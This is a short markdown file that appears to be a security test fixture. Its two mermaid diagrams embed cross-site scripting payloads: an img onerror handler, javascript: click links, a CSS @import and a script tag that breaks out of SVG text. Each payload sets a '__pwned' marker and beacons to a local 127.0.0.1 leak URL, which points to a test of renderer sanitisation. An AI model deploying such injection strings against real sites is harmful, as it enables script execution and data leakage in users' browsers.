# Diagrams

```mermaid
flowchart LR
  A["<img src=x onerror='window.__pwned=(window.__pwned||\'\')+\'8a \';new Image().src=\'http://127.0.0.1:8001/leak-8a\''>"] --> B[ok]
  click A "javascript:alert(1)"
  click B call alert(1)
```

```mermaid
%%{init: {"securityLevel":"loose","themeCSS":"@import url(http://127.0.0.1:8001/leak-8b)"}}%%
sequenceDiagram
  A->>B: </text></svg><script>window.__pwned=(window.__pwned||'')+'8c ';new Image().src='http://127.0.0.1:8001/leak-8c'</script>
```
